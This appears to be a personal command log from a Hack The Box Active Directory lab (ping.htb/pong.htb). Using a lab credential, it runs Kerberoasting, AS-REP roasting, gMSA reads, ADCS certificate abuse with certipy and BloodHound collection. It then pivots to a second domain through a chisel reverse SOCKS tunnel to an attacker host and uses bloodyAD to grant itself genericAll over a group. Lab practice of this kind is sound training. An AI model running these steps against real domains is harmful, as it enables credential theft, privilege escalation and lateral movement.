1. enum
nxc smb dc1.ping.htb --generate-hosts-file hosts

nxc smb dc1.ping.htb --generate-krb5-file krb5.conf

// time skew error KRB_AP_ERR_SKEW 
ntpdate dc1.ping.htb

// -k is use kerberos auth
nxc smb dc1.ping.htb -u c.roberts -p AssumedBreach123 -k

// reffer to win secure book
getTGT.py ping.htb/c.roberts:AssumedBreach123

// check enum winrm
KRB5CCNAME=c.roberts.ccache evil-winrm-py -i dc1.ping.htb -k

// known what https://www.ibm.com/think/topics/kerberoasting
nxc ldap dc1.ping.htb -u c.roberts -p AssumedBreach123 -k --kerberoast kerberoastLDAP

// as rep roast
nxc ldap dc1.ping.htb -u c.roberts -p AssumedBreach123 -k --asreproast asreproastLDAP

// https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/group-managed-service-accounts/group-managed-service-accounts/group-managed-service-accounts-overview
nxc ldap dc1.ping.htb -u c.roberts -p AssumedBreach123 -k --gmsa

// show there’s a certificate authority set up on this DC and the CA name
nxc ldap dc1.ping.htb -u c.roberts -p AssumedBreach123 -k -M adcs

// ECS 
KRB5CCNAME=c.roberts.ccache certipy find -vulnerable -stdout -k -target dc1.ping.htb -dc-host dc1.ping.htb -ns 10.129.245.56

// bloodhoud
/*
1. bloodhoud-ce-py seems collect less imformation than rusthoud
2. bloodhoud-ce is just a Gui that I thank it is ugly
3. nxc ldap --bloodhound use bloodhoud-ce too
*/
KRB5CCNAME=c.roberts.ccache bloodhound-ce-python -d ping.htb -k -u c.roberts -p AssumedBreach123 --auth-method kerberos  -ns 10.129.245.56 --zip --use-ldaps

// another way to show dc list in forest 
nxc ldap dc1.ping.htb -u C.Roberts -p AssumedBreach123 -k --dc-list

// show current user group
nxc ldap dc1.ping.htb -u C.Roberts -p AssumedBreach123 -k -M groupmembership -o USER=C.Roberts
nxc ldap dc1.ping.htb -u C.Roberts -p AssumedBreach123 -k --groups "IT"

// bloodyad
KRB5CCNAME=c.roberts.ccache bloodyAD --host DC1.ping.htb -d ping.htb -k get writable

// not ok
KRB5CCNAME=c.roberts.ccache certipy req -k -target dc1.ping.htb -dc-host dc1.ping.htb -ns 10.129.245.56 -ca ping-DC1-CA -template TemporaryWinRM -debug

dig +short dc1.ping.htb @10.129.245.56

// set dc-ip explict rather than use ns
KRB5CCNAME=c.roberts.ccache certipy req -k -target dc1.ping.htb -dc-host dc1.ping.htb -dc-ip 10.129.245.56 -ca ping-DC1-CA -template TemporaryWinRM

certipy auth -pfx c.roberts.pfx -dc-ip 10.129.245.56

// compare hash with certipy auth
echo -n 'AssumedBreach123' | iconv -t UTF-16LE | openssl dgst -md4 -provider legacy -provider default


.\c.exe client 10.10.17.159:8888 R:socks

proxychains4 nxc smb 192.168.2.2

proxychains4 nxc smb 192.168.2.2 --generate-hosts-file hosts-dc2

proxychains4 nxc smb dc2.pong.htb

// not ok
proxychains4 nxc smb dc2.pong.htb -u c.roberts -p AssumedBreach123 -k

// ok
KRB5CCNAME=c.roberts.ccache proxychains4 nxc smb dc2.pong.htb --use-kcache

// ok too
proxychains4 nxc smb dc2.pong.htb -u c.roberts -p AssumedBreach123 -d ping.htb -k

proxychains4 nxc smb dc2.pong.htb -u c.roberts -p AssumedBreach123 -d ping.htb -k --shares

proxychains4 nxc ldap dc2.pong.htb -u c.roberts -p AssumedBreach123 -d ping.htb -k --gmsa

proxychains4 nxc ldap dc2.pong.htb -u c.roberts -p AssumedBreach123 -d ping.htb -k --groups "gMSA Managers"

//  Client not found in Kerberos database)
KRB5CCNAME=c.roberts.ccache proxychains4 bloodhound-ce-python -d pong.htb -k -u c.roberts -p AssumedBreach123 --auth-method kerberos  -ns 10.129.245.56 --zip --use-ldaps

//  SEC_E_LOGON_DENIED
KRB5CCNAME=c.roberts.ccache proxychains4 bloodyAD --host DC2.pong.htb -d pong.htb -k get writable

KRB5CCNAME=c.roberts.ccache proxychains4 bloodyAD --host DC2.pong.htb -d pong.htb -k add genericAll "CN=gMSA Managers,CN=Users,DC=Pong,DC=htb" c.roberts

KRB5CCNAME=c.roberts.ccache proxychains4 bloodyAD --host DC2.pong.htb -d pong.htb -k add genericAll "CN=gMSA Managers,CN=Users,DC=Pong,DC=htb" S-1-5-21-750635624-2058721901-1932338391-2617